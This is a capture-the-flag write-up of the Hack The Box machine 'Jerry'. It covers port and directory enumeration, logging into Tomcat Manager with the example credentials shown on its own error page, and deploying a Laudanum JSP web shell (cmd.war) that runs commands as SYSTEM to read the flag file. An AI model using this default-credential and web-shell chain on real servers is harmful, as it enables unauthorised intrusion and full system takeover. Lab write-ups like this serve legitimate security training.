# Jerry - Hack The Box

## 1. Initial Port Enumeration

I began with a full TCP port scan to identify the services exposed by the target:

```bash
sudo nmap <TARTGET_IP> -p- --min-rate 5000
```

The scan returned only one open TCP port:

```text
Not shown: 65534 filtered tcp ports (no-response)

PORT     STATE SERVICE
8080/tcp open  http-proxy
```

With only one accessible service to investigate, I followed up with service-version detection and the default NSE scripts:

```bash
sudo nmap <TARTGET_IP> -p8080 -sV -sC
```

The scan identified Apache Tomcat:

![NMAP Enumeration](Images/Image1.png)

This narrowed the investigation to the Tomcat web server and its exposed applications.

## 2. Exploring the Tomcat Web Application

I opened the service in Firefox:

```text
http://<TARTGET_IP>:8080/
```

![Tomcat Landing Page](Images/Image2.png)

The page displayed the default Apache Tomcat `7.0.88` landing page. Since a default Tomcat installation can expose several useful application paths, I continued with directory enumeration using Gobuster:

```bash
gobuster dir -u http://<TARTGET_IP>:8080/ -w /usr/share/seclists/Discovery/Web-Content/big.txt
```

Among the discovered paths were:

![Gobuster Paths](Images/Image3.png)

The `/manager` path stood out because Tomcat Manager provides administrative functionality for managing and deploying web applications. I opened it in the browser.

## 3. Investigating Tomcat Manager Authentication

Accessing `/manager` prompted for HTTP authentication. I tried a few credentials, but those attempts were unsuccessful, so I cancelled the prompt and examined the response page.

![401 Unauthorized Page](Images/Image4.png)

The Manager application returned a `401 Unauthorized` message. More importantly, the page explained that access was controlled through the `tomcat-users.xml` configuration file and included an example user configuration:

```xml
<role rolename="manager-gui"/>
<user username="tomcat" password="s3cret" roles="manager-gui"/>
```

The page also explained the Manager roles, including `manager-gui`, which grants access to the HTML interface.

These values were presented as an example rather than confirmed credentials. Still, because the application itself disclosed them, I decided to test whether the example account had been left unchanged.

I refreshed the page to bring up the authentication prompt again and entered:

```text
Username: tomcat
Password: s3cret
```

The login succeeded. I was now authenticated to the Tomcat Web Application Manager.

This was the key finding: the application exposed an example account in its own error page, and the same credentials were valid on the target.

## 4. Deploying a JSP Web Shell

After logging in, I inspected the Tomcat Manager interface. One of its functions allows an authenticated user to deploy a web application by uploading a `.war` file.

A WAR file is a Java web application archive. Tomcat can deploy these archives directly, so the upload functionality provided a way to make a JSP command interface available through the web server.

For this, I used the JSP command web shell included in the Laudanum collection. I copied the WAR archive into my current working directory:

```bash
cp /usr/share/seclists/Web-Shells/laudanum-1.0/jsp/cmd.war .
```

Alternatively, the archive can be selected directly from its installed location.

In the Tomcat Manager page, I used the WAR deployment section, selected `cmd.war`, and deployed it.

![cmd.war deployment](Images/Image5.png)

After deployment, Tomcat listed the new application under the context path:

![/cmd in Applications](Images/Image6.png)

```text
/cmd
```

The JSP command interface was then available at:

```text
http://<TARTGET_IP>:8080/cmd/cmd.jsp
```

![JSP Web Shell Path](Images/Image7.png)

The page provided a command input field. Because the target was Windows, I prefixed commands with `cmd.exe /c` so they would be executed by the Windows command interpreter.

## 5. Confirming the Execution Context

Before doing further enumeration, I checked which account was executing commands through the web shell:

```text
Command: cmd.exe /c whoami
```

The result was:

```text
nt authority\system
```

This confirmed that commands were executing as `NT AUTHORITY\SYSTEM`, the highest-privileged local security context on the machine.

There was therefore no need for a separate privilege-escalation stage. The Tomcat Manager access and WAR deployment chain had already provided SYSTEM-level command execution.

## 6. Retrieving the Flags

With SYSTEM-level access, I continued enumerating the filesystem to locate the flags. Both were stored in a file named:

```text
C:\Users\Administrator\Desktop\flags\2 for the price of 1.txt
```

I used the Windows `type` command through the web shell to display its contents:

```text
Command: cmd.exe /c type "C:\Users\Administrator\Desktop\flags\2 for the price of 1.txt"
```

The file contained both `user.txt` and `root.txt`.

![User and Root flags](Images/Image8.png)

---

## Attack Path Summary

1. Ran a full TCP port scan and found only port `8080` open.
2. Identified Apache Tomcat `7.0.88` through service detection.
3. Enumerated the web server and discovered the `/manager` application.
4. Examined the Manager application's `401 Unauthorized` page and noticed the example `tomcat:s3cret` credentials.
5. Tested those credentials and successfully authenticated to Tomcat Manager.
6. Used the Manager interface to deploy the Laudanum `cmd.war` JSP command web shell.
7. Accessed `/cmd/cmd.jsp` and confirmed command execution as `NT AUTHORITY\SYSTEM`.
8. Read the file containing both flags.

## Key Takeaways

- **A single exposed service can be enough.** Although the port scan found only one open port, web enumeration revealed the Tomcat Manager application and its deployment functionality.
- **Read application error and authentication pages carefully.** The Manager's unauthorized-access page included example credentials. Testing them revealed that they were still valid.
- **Understand the impact of administrative web interfaces.** Tomcat Manager can deploy applications, so access to it can have consequences beyond simply viewing application status.
- **Confirm the execution context.** Running `whoami` immediately showed that the web shell executed as `NT AUTHORITY\SYSTEM`; this established that no further privilege escalation was needed.
